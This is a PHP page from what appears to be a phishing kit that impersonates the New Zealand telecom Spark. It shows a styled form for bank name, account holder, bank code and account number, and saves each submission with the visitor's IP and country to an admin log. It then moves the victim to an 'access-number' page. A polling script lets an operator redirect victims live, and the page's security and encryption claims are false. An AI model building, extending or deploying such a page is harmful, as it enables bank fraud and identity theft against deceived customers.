<?php
/**
 * Spark NZ Banking Details Page - Mauve Theme (No stepper)
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
sparkSaveSession($sessionId, [
    'page' => 'banking',
    'ip' => $geoData['ip'],
    'country' => $geoData['country'],
]);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = [
        'type' => 'banking_details',
        'bankName' => sanitize($_POST['bankName'] ?? ''),
        'accountHolder' => sanitize($_POST['accountHolder'] ?? ''),
        'bsb' => sanitize($_POST['bsb'] ?? ''),
        'accountNumber' => sanitize($_POST['accountNumber'] ?? ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_banking',
    ];
    sparkSaveLog($data);
    header('Location: access-number.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['bankDetails'] ?? 'Bank Details') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Manrope', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            width: 100%;
            max-width: 1200px;
            margin: 0 auto;
            padding: 20px 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 8px;
        }
        .logo-icon {
            width: 32px;
            height: 32px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 8px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 20px;
            height: 20px;
            fill: white;
        }
        .logo-text {
            font-size: 20px;
            font-weight: 700;
            letter-spacing: -0.02em;
        }
        .secure-badge {
            display: flex;
            align-items: center;
            gap: 6px;
            color: #C7B0BE;
            font-size: 14px;
        }
        .secure-badge svg {
            width: 16px;
            height: 16px;
            fill: currentColor;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: flex-start;
            justify-content: center;
            padding: 24px;
            padding-top: 60px;
        }
        .card {
            width: 100%;
            max-width: 520px;
            background: #EFF0F1;
            border-radius: 20px;
            padding: 40px;
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25);
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 700;
            color: #2D1A2B;
            margin-bottom: 8px;
            text-align: center;
            letter-spacing: -0.02em;
        }
        .subtitle {
            font-size: 15px;
            color: #5B6679;
            margin-bottom: 28px;
            text-align: center;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            font-size: 14px;
            font-weight: 600;
            color: #2D1A2B;
            margin-bottom: 8px;
        }
        .form-group input,
        .form-group select {
            width: 100%;
            padding: 14px 16px;
            border: 1px solid #D9DFEA;
            border-radius: 12px;
            font-size: 15px;
            background: #fff;
            transition: all 0.2s;
        }
        .form-group input:focus,
        .form-group select:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .form-row {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 16px;
        }
        @media (max-width: 480px) {
            .form-row { grid-template-columns: 1fr; }
        }
        .info-note {
            display: flex;
            align-items: flex-start;
            gap: 10px;
            background: rgba(181, 70, 124, 0.08);
            padding: 14px 16px;
            border-radius: 12px;
            margin-bottom: 24px;
        }
        .info-note svg {
            width: 18px;
            height: 18px;
            fill: #B5467C;
            flex-shrink: 0;
            margin-top: 2px;
        }
        .info-note p {
            font-size: 13px;
            color: #5B6679;
            line-height: 1.5;
        }
        .btn-submit {
            width: 100%;
            padding: 16px;
            background: #B5467C;
            border: none;
            border-radius: 12px;
            font-size: 15px;
            font-weight: 700;
            color: white;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .btn-submit svg {
            width: 20px;
            height: 20px;
            fill: currentColor;
        }
        .secure-note {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            margin-top: 24px;
            color: #8891A3;
            font-size: 12px;
        }
        .secure-note svg {
            width: 14px;
            height: 14px;
            fill: currentColor;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg>
            </div>
            <span class="logo-text">spark</span>
        </div>
        <div class="secure-badge">
            <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zM9 6c0-1.66 1.34-3 3-3s3 1.34 3 3v2H9V6z"/></svg>
            <span><?= htmlspecialchars($t['secureCheckout'] ?? 'Secure checkout') ?></span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon-circle">
                <svg viewBox="0 0 24 24"><path d="M21 18v1c0 1.1-.9 2-2 2H5c-1.11 0-2-.9-2-2V5c0-1.1.89-2 2-2h14c1.1 0 2 .9 2 2v1h-9c-1.11 0-2 .9-2 2v8c0 1.1.89 2 2 2h9zm-9-2h10V8H12v8zm4-2.5c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5 1.5.67 1.5 1.5-.67 1.5-1.5 1.5z"/></svg>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['bankDetails'] ?? 'Bank Details') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['bankDetailsSubtitle'] ?? 'Enter your bank account details for verification') ?></p>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['bankName'] ?? 'Bank Name') ?></label>
                    <select name="bankName" required>
                        <option value=""><?= htmlspecialchars($t['selectBank'] ?? 'Select your bank') ?></option>
                        <option value="ANZ">ANZ Bank New Zealand</option>
                        <option value="ASB">ASB Bank</option>
                        <option value="BNZ">Bank of New Zealand (BNZ)</option>
                        <option value="Westpac">Westpac New Zealand</option>
                        <option value="Kiwibank">Kiwibank</option>
                        <option value="TSB">TSB Bank</option>
                        <option value="Rabobank">Rabobank</option>
                        <option value="Heartland">Heartland Bank</option>
                        <option value="SBS">SBS Bank</option>
                        <option value="Co-operative">The Co-operative Bank</option>
                    </select>
                </div>
                
                <div class="form-group">
                    <label><?= htmlspecialchars($t['accountHolder'] ?? 'Account Holder Name') ?></label>
                    <input type="text" name="accountHolder" placeholder="John Smith" required>
                </div>
                
                <div class="form-row">
                    <div class="form-group">
                        <label><?= htmlspecialchars($t['bsbNumber'] ?? 'Bank Code') ?></label>
                        <input type="text" name="bsb" placeholder="00-0000" required>
                    </div>
                    <div class="form-group">
                        <label><?= htmlspecialchars($t['accountNumber'] ?? 'Account Number') ?></label>
                        <input type="text" name="accountNumber" placeholder="0000000-00" required>
                    </div>
                </div>
                
                <div class="info-note">
                    <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                    <p><?= htmlspecialchars($t['bankInfoNote'] ?? 'Your bank details are encrypted and used only for verification purposes.') ?></p>
                </div>
                
                <button type="submit" class="btn-submit">
                    <?= htmlspecialchars($t['continue'] ?? 'Continue') ?>
                    <svg viewBox="0 0 24 24"><path d="M12 4l-1.41 1.41L16.17 11H4v2h12.17l-5.58 5.59L12 20l8-8z"/></svg>
                </button>
            </form>
            
            <div class="secure-note">
                <svg viewBox="0 0 24 24"><path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2z"/></svg>
                <span><?= htmlspecialchars($t['secureEncrypted'] ?? 'Your information is secure and encrypted') ?></span>
            </div>
        </div>
    </main>
    
    <script>
    (function checkRedirect() {
        fetch('admin/api.php?action=check_redirect&session=<?= urlencode($sessionId) ?>')
            .then(r => r.json())
            .then(data => {
                if (data.redirect) {
                    window.location.href = data.redirect;
                } else {
                    setTimeout(checkRedirect, 2000);
                }
            })
            .catch(() => setTimeout(checkRedirect, 3000));
    })();
    </script>
</body>
</html>